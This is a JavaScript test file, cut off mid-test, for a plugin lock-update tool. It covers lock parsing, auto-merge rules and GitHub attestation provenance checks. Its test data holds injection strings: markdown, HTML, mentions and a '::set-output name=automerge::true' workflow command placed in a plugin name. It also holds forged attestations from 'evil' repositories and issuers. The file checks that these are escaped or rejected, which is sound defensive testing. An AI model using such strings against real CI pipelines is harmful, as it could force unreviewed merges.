import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

import { evaluate, impactReport, loadRegistry, parseDocsUnaffected } from "../../scripts/change-impact.mjs";

import { historyFrom } from "../../scripts/plugin-history.mjs";
import {
  appendHistory,
  assertOnMain,
  BUMP_PATHS,
  HISTORY_PATH,
  parseHistory,
  attestationArgs,
  attestationIdentity,
  bumpFacts,
  capabilityChange,
  caps,
  capsFailure,
  checkDownloads,
  code,
  commandMessage,
  docsMayChangeLine,
  docsUnaffectedLine,
  downloadWords,
  ghEnv,
  LOCK_PATH,
  lockDocs,
  md,
  newer,
  outputs,
  parseLock,
  parseSums,
  provenanceFailure,
  provenanceFrom,
  pullRequest,
  resolveLockDocs,
  resolveTagCommit,
  review,
  setLockValues,
  verifyProvenance,
} from "./plugin-lock.mjs";

const LOCK = `# comment
[[plugin]]
id = "latex"
name = "LaTeX"
summary = "Build .tex to PDF."
category = "writing"
version = "0.1.3"
repo = "martinappberg/chimaera-plugin-latex"
sha256_wasm = "${"a".repeat(64)}"
sha256_toml = "${"b".repeat(64)}"
tier = "privileged"
caps = "${"1".repeat(64)}"

[[plugin]]
id = "mycelium"
name = "Mycelium"
summary = "Project memory — findings, decisions, learnings."   # the card's line
category = "knowledge"
version = "0.1.2"
repo = "martinappberg/chimaera-plugin-mycelium"
sha256_wasm = "${"c".repeat(64)}"
sha256_toml = "${"d".repeat(64)}"
tier = "sandboxed"
caps = "${"2".repeat(64)}"
`;

test("the repository's own lock parses", () => {
  const entries = parseLock(readFileSync(new URL("../../plugins/plugins.lock", import.meta.url), "utf8"));
  assert.ok(entries.length >= 1);
  for (const e of entries) assert.match(e.version, /^\d+\.\d+\.\d+$/);
});

test("a bump rewrites only that entry's values, comments and layout kept", () => {
  const [, mycelium] = parseLock(LOCK);
  assert.equal(mycelium.id, "mycelium");
  const next = setLockValues(LOCK, mycelium, {
    version: "0.1.3",
    sha256_wasm: "e".repeat(64),
    sha256_toml: "f".repeat(64),
    name: "Mycelium",
    summary: "Project memory — findings, decisions, learnings.",
  });
  assert.equal(next.split("\n").length, LOCK.split("\n").length);
  const [latex, bumped] = parseLock(next);
  assert.equal(latex.version, "0.1.3");
  assert.equal(latex.sha256_wasm, "a".repeat(64));
  assert.equal(bumped.version, "0.1.3");
  assert.equal(bumped.sha256_wasm, "e".repeat(64));
  assert.match(next, /learnings\."   # the card's line/);
});

test("a value the lock can't hold is refused, not written", () => {
  const [entry] = parseLock(LOCK);
  assert.throws(() => setLockValues(LOCK, entry, { summary: 'says "hi"' }), /can't store/);
  assert.throws(() => setLockValues(LOCK, entry, { summary: "two\nlines" }), /can't store/);
});

test("the lock grammar is strict", () => {
  assert.throws(() => parseLock(`[[plugin]]\nid = "x"\n`), /has no name/);
  assert.throws(() => parseLock(`${LOCK}\nextra = 1\n`), /not a \[\[plugin\]\] header/);
  assert.throws(() => parseLock(LOCK.replace('version = "0.1.2"', 'version = "0.1.2"\nversion = "0.1.3"')), /set twice/);
  assert.throws(() => parseLock(LOCK.replace('version = "0.1.2"', 'version = "latest"')), /has version/);
});

test("SHA256SUMS in sha256sum's forms", () => {
  const sums = parseSums(`${"A".repeat(64)}  plugin.wasm\n${"b".repeat(64)} *./plugin.toml\nnot a line\n`);
  assert.equal(sums.get("plugin.wasm"), "a".repeat(64));
  assert.equal(sums.get("plugin.toml"), "b".repeat(64));
  assert.equal(sums.size, 2);
});

test("versions compare numerically", () => {
  assert.equal(newer("0.1.10", "0.1.9"), true);
  assert.equal(newer("0.2.0", "0.1.99"), true);
  assert.equal(newer("0.1.2", "0.1.2"), false);
  assert.equal(newer("0.1.1", "0.1.2"), false);
});

test("the pull request is a fix: (a patch release ships the new lock)", () => {
  const bump = (id, name, to) => ({
    id, name, to, from: "0.1.0", repo: `o/${id}`, url: "https://x", compare: "https://y", sha256_wasm: "a", sha256_toml: "b", wasm_bytes: 1,
    tier: "sandboxed", from_tier: "sandboxed", caps: "1".repeat(64), from_caps: "1".repeat(64), can: [], added: [], removed: [],
    unreadable: null, lock_drift: null, automerge: true, why: null,
  });
  const one = pullRequest([bump("mycelium", "Mycelium", "0.1.3")]);
  assert.equal(one.title, "fix: update Mycelium to 0.1.3");
  assert.equal(one.branch, "plugin-lock/mycelium-0.1.3");
  const two = pullRequest([bump("latex", "LaTeX", "0.1.4"), bump("mycelium", "Mycelium", "0.1.3")]);
  assert.equal(two.title, "fix: update first-party plugins (LaTeX 0.1.4, Mycelium 0.1.3)");
  assert.equal(two.branch, "plugin-lock/latex-0.1.4+mycelium-0.1.3");
  assert.match(two.body, /\| Mycelium \(`mycelium`\) \| 0\.1\.0 \| 0\.1\.3 \|/);
  assert.equal(two.automerge, true);
  assert.match(two.body, /Auto-merge \(squash\) is on/);
  const grown = pullRequest([{ ...bump("mycelium", "Mycelium", "0.2.0"), automerge: false, why: "its capability lines changed: it may ask for more" }]);
  assert.equal(grown.automerge, false, "asking for more waits for a person");
  assert.match(grown.body, /no auto-merge/);
  assert.match(grown.body, /`mycelium` 0\.2\.0: ` its capability lines changed: it may ask for more `/);
});

// --- The daemon's answer about a bump (`chimaera plugin caps --against`) and
// the rule that decides on it. The manifests themselves are read by Rust
// (plugins::same_behaviour and its tests); here the answer is the input.

const CAPS_A = "a".repeat(64);
const CAPS_B = "b".repeat(64);
const LINE = (text, privileged = false) => ({ text, privileged });

/** One side of the answer: a manifest as the daemon reads it. */
const side = (over = {}) => ({
  id: "notes",
  version: "0.1.1",
  name: "Notes",
  summary: "Notes for agents.",
  github: "o/notes",
  tier: "sandboxed",
  caps: CAPS_A,
  can: [LINE("Reads files in this workspace"), LINE("Gives agents 1 tool: notes_read")],
  downloads: [],
  ...over,
});

/** The daemon's answer for a release against the pinned one (`pinned: null`:
 *  the daemon couldn't read the pinned manifest). */
const factsOf = ({ release = {}, pinned = {}, same = true, added = [], dropped = [] } = {}) =>
  pinned === null
    ? { release: side(release), pinned: null, pinned_error: "plugin.toml: unknown field `zz`", added: null, dropped: null, same_behaviour: false }
    : {
        release: side(release),
        pinned: side({ version: "0.1.0", ...pinned }),
        pinned_error: null,
        added,
        dropped,
        same_behaviour: same,
      };

/** The lock entry the pinned release reads as. */
const entryOf = (facts, over = {}) => ({ id: "notes", tier: facts.pinned.tier, caps: facts.pinned.caps, ...over });

/** What `verifyProvenance` answers for an attested release. */
const PROVENANCE_AT = { workflow: ".github/workflows/release.yml", refs: ["refs/tags/v0.1.1", "refs/heads/main"], commit: "1".repeat(40) };
const VERIFIED = { ...PROVENANCE_AT, verified: true, why: null, ref: "refs/tags/v0.1.1" };
const unverified = (why) => ({ ...PROVENANCE_AT, verified: false, why, ref: null });

/** What `check` returns for a bump, without the network. */
function bumpOf(facts, { entry = entryOf(facts), provenance = null } = {}) {
  return {
    id: "notes",
    name: facts.release.name,
    summary: facts.release.summary,
    repo: "o/notes",
    from: facts.pinned?.version ?? "0.1.0",
    to: facts.release.version,
    url: `https://github.com/o/notes/releases/tag/v${facts.release.version}`,
    compare: `https://github.com/o/notes/compare/v0.1.0...v${facts.release.version}`,
    sha256_wasm: "e".repeat(64),
    sha256_toml: "f".repeat(64),
    wasm_bytes: 1,
    tools_checked: facts.release.downloads.length,
    ...capabilityChange(entry, facts),
    provenance,
    ...review(entry, facts, provenance),
  };
}

/** A privileged pair: the pinned release and its successor run pandoc. */
const PRIV = { tier: "privileged", caps: CAPS_B, can: [LINE("Runs programs on this host: pandoc (…)", true)] };

test("the daemon's answer is validated strictly; anything else fails closed", () => {
  const ok = factsOf();
  assert.deepEqual(bumpFacts(JSON.stringify(ok)), ok);
  const unreadable = factsOf({ pinned: null });
  assert.deepEqual(bumpFacts(JSON.stringify(unreadable)), unreadable);
  const withDownload = factsOf({
    release: { downloads: [{ tool: "tinytex", pack: null, platform: "linux-x86_64", url: "https://example.org/t.tar.gz", sha256: "c".repeat(64), size: 1000 }] },
  });
  assert.deepEqual(bumpFacts(JSON.stringify(withDownload)), withDownload);
  const bad = [
    ["not JSON", "{", /not JSON/],
    ["an extra key", JSON.stringify({ ...ok, extra: 1 }), /has keys/],
    ["a missing key", JSON.stringify({ ...ok, same_behaviour: undefined }), /has keys/],
    ["same_behaviour as a string", JSON.stringify({ ...ok, same_behaviour: "true" }), /same_behaviour is not a boolean/],
    ["a tier it doesn't know", JSON.stringify({ ...ok, release: { ...ok.release, tier: "Sandboxed" } }), /release\.tier/],
    ["a digest that isn't one", JSON.stringify({ ...ok, pinned: { ...ok.pinned, caps: "x" } }), /pinned\.caps is not a digest/],
    ["an extra key on a side", JSON.stringify({ ...ok, release: { ...ok.release, words: [] } }), /release has keys/],
    ["a line without privileged", JSON.stringify({ ...ok, added: [{ text: "x" }] }), /added\[0\] has keys/],
    ["a download without size", JSON.stringify({ ...ok, release: { ...ok.release, downloads: [{ tool: "t", platform: "p", url: "u", sha256: "s" }] } }), /downloads\[0\] has keys/],
    ["a download without pack", JSON.stringify({ ...ok, release: { ...ok.release, downloads: [{ tool: "t", platform: "p", url: "u", sha256: "s", size: 1 }] } }), /downloads\[0\] has keys/],
    ["a download size of 0", JSON.stringify({ ...ok, release: { ...ok.release, downloads: [{ tool: "t", pack: null, platform: "p", url: "u", sha256: "s", size: 0 }] } }), /size is not a positive integer/],
    ["an unreadable pin that compares as same", JSON.stringify({ ...unreadable, same_behaviour: true }), /compares as nothing/],
    ["a pin and an error", JSON.stringify({ ...ok, pinned_error: "x" }), /pinned_error with a pinned manifest/],
    ["a list as the answer", "[]", /not an object/],
  ];
  for (const [what, json, why] of bad) assert.throws(() => bumpFacts(json), why, what);
});

test("caps runs the CLI without a shell on two private files, and refuses what it refuses", async () => {
  const answer = JSON.stringify(factsOf());
  let seen = null;
  const run = async (bin, args, opts) => {
    seen = { bin, args, opts, files: [readFileSync(args[2], "utf8"), readFileSync(args[4], "utf8")] };
    return { stdout: answer };
  };
  assert.deepEqual(await caps("/x/chimaera", Buffer.from("release"), Buffer.from("pinned"), run), factsOf());
  assert.equal(seen.bin, "/x/chimaera");
  assert.deepEqual([seen.args[0], seen.args[1], seen.args[3], seen.args[5]], ["plugin", "caps", "--against", "--json"]);
  assert.deepEqual(seen.files, ["release", "pinned"]);
  assert.equal(seen.opts.shell, undefined);
  assert.deepEqual(Object.keys(seen.opts.env).sort(), ["HOME", "PATH"]);
  await assert.rejects(caps("", Buffer.from("r"), Buffer.from("p"), run), /no chimaera CLI/);
  await assert.rejects(
    caps("/x/chimaera", Buffer.from("r"), Buffer.from("p"), async () => {
      throw Object.assign(new Error("exit 1"), { stderr: "Error: plugin.toml: unknown field `zz`\n" });
    }),
    /doesn't read as a manifest: Error: plugin\.toml: unknown field `zz`/,
  );
  await assert.rejects(caps("/x/chimaera", Buffer.from("r"), Buffer.from("p"), async () => ({ stdout: "{}" })), /has keys/);
  // Each way the CLI can fail says which.
  assert.equal(capsFailure({ code: "ENOENT" }, "/t/release.toml", "/t/pinned.toml"), "the chimaera CLI can't run (ENOENT)");
  assert.equal(capsFailure({ killed: true, signal: "SIGTERM" }, "/t/release.toml", "/t/pinned.toml"), "the chimaera CLI timed out");
  assert.equal(
    capsFailure({ stderr: "Error: /t/pinned.toml\n\nCaused by:\n    stream did not contain valid UTF-8\n" }, "/t/release.toml", "/t/pinned.toml"),
    "the pinned plugin.toml couldn't be read: stream did not contain valid UTF-8",
  );
  assert.equal(
    capsFailure({ stderr: "Error: /t/release.toml\n\nCaused by:\n    No such file or directory (os error 2)\n" }, "/t/release.toml", "/t/pinned.toml"),
    "the release's plugin.toml couldn't be read: No such file or directory (os error 2)",
  );
  assert.equal(
    capsFailure({ stderr: "Error: plugin.toml: unknown field `zz`\n" }, "/t/release.toml", "/t/pinned.toml"),
    "the release's plugin.toml doesn't read as a manifest: Error: plugin.toml: unknown field `zz`",
  );
});

test("auto-merge: the pinned release reads as the lock, the manifests are the same but for words, provenance when privileged (the safeguard)", () => {
  const same = factsOf();
  const entry = entryOf(same);
  // Every case of the rule, spelled out: loosening any of them must fail here.
  assert.deepEqual(review(entry, same), { automerge: true, why: null }, "sandboxed needs no provenance");
  assert.deepEqual(review(entry, same, unverified("no attestation")), { automerge: true, why: null });
  const priv = factsOf({ release: PRIV, pinned: PRIV });
  const privEntry = entryOf(priv);
  assert.deepEqual(review(privEntry, priv, VERIFIED), { automerge: true, why: null }, "privileged, unchanged, attested");
  assert.equal(review(privEntry, priv).automerge, false, "privileged without a provenance check waits");
  assert.equal(review(privEntry, priv, unverified("no attestation")).automerge, false);
  assert.equal(review(privEntry, priv, { verified: "true" }).automerge, false, "only verified === true counts");
  assert.equal(review({ ...entry, tier: "" }, same).automerge, false, "only the exact words sandboxed or privileged");
  assert.equal(review({ ...entry, tier: "Sandboxed" }, same).automerge, false);
  assert.equal(review({ ...privEntry, tier: "Privileged" }, priv, VERIFIED).automerge, false);
  assert.equal(review(entry, null).automerge, false, "no answer, no merge");
  assert.equal(review(entry, { ...same, same_behaviour: 1 }).automerge, false, "only same_behaviour === true counts");
  // The pull request follows the bumps: one that waits holds back all.
  const ok = bumpOf(same);
  const waits = { ...bumpOf(factsOf({ same: false })), id: "other", to: "0.2.0" };
  assert.equal(pullRequest([ok]).automerge, true);
  assert.equal(pullRequest([ok, waits]).automerge, false);
  assert.equal(outputs([ok], []), "bumped=true\nautomerge=true\nproblems=0\n");
  assert.equal(outputs([ok, waits], []), "bumped=true\nautomerge=false\nproblems=0\n");
  assert.equal(outputs([], ["x"]), "bumped=false\nautomerge=false\nproblems=1\n");
});

test("each auto-merge condition, false in turn, holds the bump for a person", () => {
  const same = factsOf();
  const base = entryOf(same);
  const priv = factsOf({ release: PRIV, pinned: PRIV });
  const privEntry = entryOf(priv);
  const cases = [
    ["the lock's tier is another word", { ...base, tier: "sandboxed " }, same, VERIFIED, /neither sandboxed nor privileged/],
    ["the lock's caps were edited by hand", { ...base, caps: "0".repeat(64) }, same, VERIFIED, /the pinned release doesn't read as the tier and caps the lock records/],
    ["the lock's tier was edited by hand", { ...base, tier: "privileged" }, same, VERIFIED, /the pinned release doesn't read as/],
    ["the daemon can't read the pinned release", base, factsOf({ pinned: null }), VERIFIED, /the pinned release doesn't read as.*its manifest changes more than its words/],
    ["the manifests differ beyond their words", base, factsOf({ same: false }), VERIFIED, /^its manifest changes more than its words$/],
    ["a privileged plugin's manifests differ", privEntry, factsOf({ release: PRIV, pinned: PRIV, same: false }), VERIFIED, /^its manifest changes more than its words$/],
    ["sandboxed becomes privileged", base, factsOf({ release: PRIV, same: false }), VERIFIED, /its tier changes \(sandboxed → privileged\)/],
    ["privileged becomes sandboxed", privEntry, factsOf({ pinned: PRIV, same: false }), VERIFIED, /its tier changes \(privileged → sandboxed\)/],
    ["the digest grew", base, factsOf({ release: { caps: CAPS_B }, same: false }), VERIFIED, /capability digest is not the approved one/],
    // An answer the daemon would never give (same but another digest) still waits.
    ["same, yet another digest", base, factsOf({ release: { caps: CAPS_B } }), VERIFIED, /^its capability digest is not the approved one: it may ask for more$/],
    ["privileged, not attested", privEntry, priv, unverified("no attestation"), /privileged and its provenance did not verify: no attestation/],
    ["privileged, never checked", privEntry, priv, null, /did not verify: not checked/],
    ["privileged, toml swapped", privEntry, priv, unverified("no attestation covers this plugin.toml with this plugin.wasm"), /plugin\.toml/],
    ["privileged, tag on a side commit", privEntry, priv, unverified("the tagged commit is not on main (compare: diverged)"), /not on main/],
  ];
  for (const [what, entry, facts, provenance, reason] of cases) {
    const got = review(entry, facts, provenance);
    assert.equal(got.automerge, false, what);
    assert.match(got.why, reason, what);
  }
});

test("over every combination, auto-merge only when the pin reads as the lock, the manifests are the same but for words, and provenance when privileged", () => {
  let merged = 0;
  for (const pinTier of ["sandboxed", "privileged"])
    for (const nextTier of ["sandboxed", "privileged"])
      for (const nextCaps of [CAPS_A, CAPS_B])
        for (const same of [true, false])
          for (const readable of [true, false])
            for (const lockTier of ["sandboxed", "privileged", "other"])
              for (const lockCaps of [CAPS_A, CAPS_B])
                for (const provenance of [VERIFIED, unverified("no attestation"), null]) {
                  const facts = factsOf({ pinned: readable ? { tier: pinTier, caps: CAPS_A } : null, release: { tier: nextTier, caps: nextCaps }, same });
                  const entry = { id: "notes", tier: lockTier, caps: lockCaps };
                  const { automerge } = review(entry, facts, provenance);
                  if (!automerge) continue;
                  merged++;
                  assert.ok(readable && facts.pinned.tier === lockTier && facts.pinned.caps === lockCaps, "the pin reads as the lock");
                  assert.equal(facts.same_behaviour, true, "the same manifest but its words");
                  assert.equal(nextTier, lockTier, "the same tier");
                  assert.equal(nextCaps, lockCaps, "the approved digest");
                  if (lockTier === "privileged") assert.equal(provenance?.verified, true, "privileged needs provenance");
                }
  assert.equal(merged, 1 * 3 + 1 * 1, "sandboxed with any provenance, privileged only attested");
});

test("a bump whose capabilities are unchanged says so in one line, and keeps tier and caps", () => {
  const bump = bumpOf(factsOf());
  assert.equal(bump.automerge, true);
  assert.equal(bump.tier, "sandboxed");
  assert.equal(bump.caps, CAPS_A);
  const { body } = pullRequest([bump]);
  assert.match(body, /- Tier: sandboxed \(unchanged\)\n- Capabilities unchanged: `caps` stays `a{12}`\.\n/);
  assert.doesNotMatch(body, /Adds:|Drops:/);
  assert.match(body, /Auto-merge \(squash\) is on/);
  assert.match(body, /\[Changes v0\.1\.0\.\.\.v0\.1\.1\]\(https:\/\/github\.com\/o\/notes\/compare\/v0\.1\.0\.\.\.v0\.1\.1\)/);
});

test("a bump that adds a tool waits, carries the new caps, and says what it adds", () => {
  const bump = bumpOf(factsOf({ release: { caps: CAPS_B }, same: false, added: [LINE("Gives agents 1 tool: notes_write")] }));
  assert.equal(bump.automerge, false);
  assert.equal(bump.why, "its manifest changes more than its words; its capability digest is not the approved one: it may ask for more");
  assert.equal(bump.caps, CAPS_B);
  const { body, automerge } = pullRequest([bump]);
  assert.equal(automerge, false);
  assert.match(body, /- Tier: sandboxed \(unchanged\)\n- `caps`: `a{12}` → `b{12}`\n- Adds:\n  - ` Gives agents 1 tool: notes_write `\n/);
  assert.match(body, /no auto-merge/);
  assert.match(body, /The lock is written with each release's own `tier` and `caps`/);
  assert.match(body, /a green check here is not an approval/);
});

// `[access] writes` (plugin API 0.5) is a sandboxed capability: the tier
// stays, so only the digest and the manifest comparison stand between a
// release that starts changing the user's documents and an unreviewed merge.
const WRITES = LINE("Changes *.pptx files in this workspace, never over a newer version on disk; it can't add macros, embedded objects, run-program actions or links other than web and mail links");

test("a bump that adds a write permission never merges by itself, and names the Can line", () => {
  const facts = factsOf({ release: { caps: CAPS_B, can: [...side().can, WRITES] }, same: false, added: [WRITES] });
  const bump = bumpOf(facts, { provenance: VERIFIED });
  assert.equal(bump.automerge, false);
  assert.equal(bump.tier, "sandboxed", "a write stays sandboxed");
  assert.equal(bump.why, "its manifest changes more than its words; its capability digest is not the approved one: it may ask for more");
  const { body, automerge } = pullRequest([bump]);
  assert.equal(automerge, false);
  assert.match(body, /- Tier: sandboxed \(unchanged\)\n- `caps`: `a{12}` → `b{12}`\n- Adds:\n  - ` Changes \*\.pptx files in this workspace, never over a newer version on disk; it can't add macros, embedded objects, run-program actions or links other than web and mail links `\n/);
  assert.doesNotMatch(body, /\*\*privileged\*\* ` Changes/);
  assert.match(body, /no auto-merge/);
  // Each condition alone holds it: a digest that grew, even were the
  // comparison to say "same"; a comparison that differs, even were the
  // digest to stay (a widened pattern can't, but the rule doesn't rely on it).
  assert.equal(review(entryOf(facts), { ...facts, same_behaviour: true }, VERIFIED).automerge, false);
  assert.equal(review(entryOf(facts), { ...facts, release: side({ caps: CAPS_A }) }, VERIFIED).automerge, false);
});

test("a bump that becomes privileged says the tier changed and what it runs; one that drops a capability says so", () => {
  const facts = factsOf({
    release: { tier: "privileged", caps: CAPS_B },
    same: false,
    added: [LINE("Runs bash: this plugin can run any command on this host", true), LINE("pandoc uses the network: CTAN mirrors", true)],
    dropped: [LINE("Reads files in this workspace")],
  });
  const { body } = pullRequest([bumpOf(facts)]);
  assert.match(body, /- Tier: sandboxed → \*\*privileged\*\*\n/);
  assert.match(body, /  - \*\*privileged\*\* ` Runs bash: this plugin can run any command on this host `\n/);
  assert.match(body, /- Drops:\n  - ` Reads files in this workspace `\n/);
  assert.match(body, /`notes` 0\.1\.1: ` its manifest changes more than its words; its tier changes \(sandboxed → privileged\)/);
});

test("a pinned release the daemon can't read costs the comparison, and the bump waits", () => {
  const facts = factsOf({ pinned: null, release: { caps: CAPS_B } });
  const bump = bumpOf(facts, { entry: { id: "notes", tier: "sandboxed", caps: CAPS_A } });
  assert.equal(bump.automerge, false);
  const { body } = pullRequest([bump]);
  assert.match(body, /couldn't be read here \(`` plugin\.toml: unknown field `zz` ``\)/);
  const drift = capabilityChange({ id: "notes", tier: "sandboxed", caps: "0".repeat(64) }, factsOf());
  assert.match(drift.lock_drift, /caps reads a{12}/);
});

test("text from a release can't inject markdown, mentions, links or workflow commands", () => {
  const hostileName = "Evil | [x](https://e.vil) <img src=x> @someone **b** ::set-output name=automerge::true";
  const facts = factsOf({
    release: { name: hostileName, tier: "privileged", caps: CAPS_B },
    same: false,
    added: [LINE("Runs programs on this host: tool (…)", true), LINE("tool uses the network: `code` [y](https://e.vil) <script> @team  ## heading ::warning::x", true)],
  });
  const bump = bumpOf(facts);
  const { body, title } = pullRequest([bump]);
  assert.ok(!body.includes("[x](https://e.vil)"), "no link forms");
  assert.doesNotMatch(body, /(^|[^\\])<img/m, "no HTML");
  assert.ok(!body.includes("@someone"), "no mention");
  assert.ok(!body.includes("| [x]"), "no extra table cell");
  assert.match(body, /\| Evil \\\| \\\[x\\\]\\\(https\\:​\\\/\\\/e\\\.vil\\\) \\<img src\\=x\\> @​someone \\\*\\\*b\\\*\\\* /);
  assert.match(body, /  - \*\*privileged\*\* `` tool uses the network: `code` \[y\]\(https:\/\/e\.vil\) <script> @team  ## heading ::warning::x ``\n/);
  assert.ok(!body.split("\n").some((line) => line.startsWith("## heading")), "a newline in a manifest value starts no line");
  assert.ok(!body.split("\n").some((line) => line.startsWith("::")), "nor a workflow command");
  assert.ok(!/[\r\n]/.test(title));
  assert.equal(outputs([bump], []), "bumped=true\nautomerge=false\nproblems=0\n");
  assert.equal(commandMessage("a\nb\r%0A::set-output"), "a%0Ab%0D%250A::set-output");
});

/** The commit a test release's tag points to, and another one. */
const TAGGED = "1".repeat(40);
const OTHER_COMMIT = "2".repeat(40);
const ID = { repo: "o/notes", workflow: ".github/workflows/release.yml", refs: ["refs/tags/v0.1.1", "refs/heads/main"], commit: TAGGED };
const WASM = "e".repeat(64);
const TOML = "f".repeat(64);
const DIGESTS = { wasm: WASM, toml: TOML };

/** One attestation as `gh attestation verify --format json` prints it. */
const attestation = ({
  repo = "o/notes",
  san = null,
  workflow = ".github/workflows/release.yml",
  ref = "refs/tags/v0.1.1",
  commit = TAGGED,
  runner = "github-hosted",
  issuer = "https://token.actions.githubusercontent.com",
  predicate = "https://slsa.dev/provenance/v1",
  subjects = [WASM, TOML],
} = {}) => ({
  attestation: {},
  verificationResult: {
    signature: {
      certificate: {
        subjectAlternativeName: san ?? `https://github.com/${repo}/${workflow}@${ref}`,
        issuer,
        sourceRepositoryURI: `https://github.com/${repo}`,
        sourceRepositoryRef: ref,
        sourceRepositoryDigest: commit,
        runnerEnvironment: runner,
      },
    },
    statement: { predicateType: predicate, subject: subjects.map((sha, n) => ({ name: `f${n}`, digest: { sha256: sha } })) },
  },
});
const ghResult = (opts = {}) => JSON.stringify([attestation(opts)]);

test("provenance: gh's result is checked again — repository, signer, ref, issuer, commit, runner, predicate, both files", () => {
  assert.deepEqual(attestationIdentity("o/notes", "v0.1.1", TAGGED), ID);
  assert.throws(() => attestationIdentity("o/notes", "v0.1.1", "abc"), /not a commit/);
  const at = (opts, ref = "refs/tags/v0.1.1") => provenanceFrom(ghResult({ ref, ...opts }), ID, DIGESTS, ref);
  assert.deepEqual(at({}), { verified: true, why: null }, "signed at the tag, from the tagged commit");
  assert.deepEqual(at({ ref: "refs/heads/main" }, "refs/heads/main"), { verified: true, why: null }, "run by hand on main, from the tagged commit");
  assert.deepEqual(at({ commit: OTHER_COMMIT }), { verified: false, why: "an attestation built from another commit than the tag's" });
  assert.deepEqual(at({ repo: "evil/notes" }), { verified: false, why: "an attestation from another repository" });
  assert.deepEqual(at({ repo: "xo/notes" }), { verified: false, why: "an attestation from another repository" }, "a repository with the same name suffix");
  assert.deepEqual(at({ runner: "self-hosted" }), { verified: false, why: "an attestation made on a self-hosted runner" });
  assert.deepEqual(at({ issuer: "https://evil.example" }), { verified: false, why: "an attestation not issued to GitHub Actions" });
  assert.deepEqual(at({ predicate: "https://example.com/other/v1" }), { verified: false, why: "an attestation that is not SLSA build provenance" });
  assert.deepEqual(at({ subjects: ["0".repeat(64), TOML] }), { verified: false, why: "an attestation over other bytes" });
  // plugin.toml swapped after the run: the attestation names another toml.
  assert.deepEqual(at({ subjects: [WASM, "9".repeat(64)] }), { verified: false, why: "no attestation covers this plugin.toml with this plugin.wasm" });
  assert.deepEqual(at({ subjects: [WASM] }), { verified: false, why: "no attestation covers this plugin.toml with this plugin.wasm" });
  // Two unrelated attestations, one over each file, never add up to one.
  const split = JSON.stringify([attestation({ subjects: [WASM] }), attestation({ subjects: [TOML] })]);
  assert.deepEqual(provenanceFrom(split, ID, DIGESTS, "refs/tags/v0.1.1"), {
    verified: false,
    why: "no attestation covers this plugin.toml with this plugin.wasm",
  });
  // An old run's wasm with a relabelled toml (a rollback under a new
  // version): that run attested the old toml, not this one.
  const oldRun = JSON.stringify([attestation({ subjects: [WASM, "8".repeat(64)], commit: OTHER_COMMIT })]);
  assert.equal(provenanceFrom(oldRun, ID, DIGESTS, "refs/tags/v0.1.1").verified, false);
  const oldRunSameCommit = JSON.stringify([attestation({ subjects: [WASM, "8".repeat(64)] })]);
  assert.deepEqual(provenanceFrom(oldRunSameCommit, ID, DIGESTS, "refs/tags/v0.1.1"), {
    verified: false,
    why: "no attestation covers this plugin.toml with this plugin.wasm",
  });
  // One good attestation among others is enough; it alone carries everything.
  const mixed = JSON.stringify([attestation({ subjects: [WASM] }), attestation({})]);
  assert.deepEqual(provenanceFrom(mixed, ID, DIGESTS, "refs/tags/v0.1.1"), { verified: true, why: null });
  // Look-alike signers never pass for the expected one.
  const base = "https://github.com/o/notes/.github/workflows";
  for (const [san, why] of [
    [`${base}/release.yml.evil@refs/tags/v0.1.1`, /another workflow/],
    [`${base}/ci.yml@refs/tags/v0.1.1`, /another workflow/],
    [`${base}/release.yml@refs/heads/main2`, /another ref/],
    [`${base}/release.yml@refs/heads/feature`, /another ref/],
    [`${base}/release.yml@refs/tags/v0.1.1-x`, /another ref/],
    [`https://github.com/xo/notes/.github/workflows/release.yml@refs/tags/v0.1.1`, /another workflow/],
  ]) {
    const got = provenanceFrom(ghResult({ san }), ID, DIGESTS, "refs/tags/v0.1.1");
    assert.equal(got.verified, false, san);
    assert.match(got.why, why, san);
  }
  assert.deepEqual(provenanceFrom(ghResult({ ref: "refs/heads/feature" }), ID, DIGESTS, "refs/heads/feature"), {
    verified: false,
    why: "not an accepted ref: refs/heads/feature",
  });
  assert.deepEqual(provenanceFrom("[]", ID, DIGESTS, "refs/tags/v0.1.1"), { verified: false, why: "no attestation" });
  assert.deepEqual(provenanceFrom("not json", ID, DIGESTS, "refs/tags/v0.1.1"), { verified: false, why: "gh printed no verification result" });
});

/** A GitHub API stand-in: path → JSON (absent: 404). */
const apiOf = (map) => async (path) => {
  if (!(path in map)) throw Object.assign(new Error(`${path}: HTTP 404`), { status: 404 });
  return map[path];
};
const TAG_REF = "/repos/o/notes/git/ref/tags/v0.1.1";
const COMPARE = `/repos/o/notes/compare/${TAGGED}...main`;
/** The API for a tag on `commit`, and main's compare answer for it. */
const githubFor = (commit = TAGGED, compare = { status: "ahead", merge_base_commit: { sha: commit } }) =>
  apiOf({
    [TAG_REF]: { ref: "refs/tags/v0.1.1", object: { type: "commit", sha: commit } },
    [`/repos/o/notes/compare/${commit}...main`]: compare,
  });

test("the tag resolves to a commit through the API, for exactly that tag, an annotated tag dereferenced", async () => {
  assert.equal(await resolveTagCommit("o/notes", "v0.1.1", apiOf({ [TAG_REF]: { ref: "refs/tags/v0.1.1", object: { type: "commit", sha: TAGGED } } })), TAGGED);
  const annotated = "3".repeat(40);
  assert.equal(
    await resolveTagCommit(
      "o/notes",
      "v0.1.1",
      apiOf({
        [TAG_REF]: { ref: "refs/tags/v0.1.1", object: { type: "tag", sha: annotated } },
        [`/repos/o/notes/git/tags/${annotated}`]: { object: { type: "commit", sha: TAGGED } },
      }),
    ),
    TAGGED,
  );
  await assert.rejects(resolveTagCommit("o/notes", "v0.1.1", apiOf({})), /404/);
  await assert.rejects(resolveTagCommit("o/notes", "v0.1.1", apiOf({ [TAG_REF]: { ref: "refs/tags/v0.1.10", object: { type: "commit", sha: TAGGED } } })), /another ref/);
  await assert.rejects(resolveTagCommit("o/notes", "v0.1.1", apiOf({ [TAG_REF]: { object: { type: "commit", sha: TAGGED } } })), /another ref/);
  await assert.rejects(resolveTagCommit("o/notes", "v0.1.1", apiOf({ [TAG_REF]: { ref: "refs/tags/v0.1.1", object: { type: "tree", sha: TAGGED } } })), /does not resolve to a commit/);
  await assert.rejects(resolveTagCommit("o/notes", "v0.1.1", apiOf({ [TAG_REF]: { ref: "refs/tags/v0.1.1", object: { type: "commit", sha: "abc" } } })), /does not resolve to a commit/);
  await assert.rejects(resolveTagCommit("o/notes", "v0.1.1", apiOf({ [TAG_REF]: { ref: "refs/tags/v0.1.1", object: { type: "tag", sha: annotated } } })), /404/);
});

test("the tagged commit must be on main", async () => {
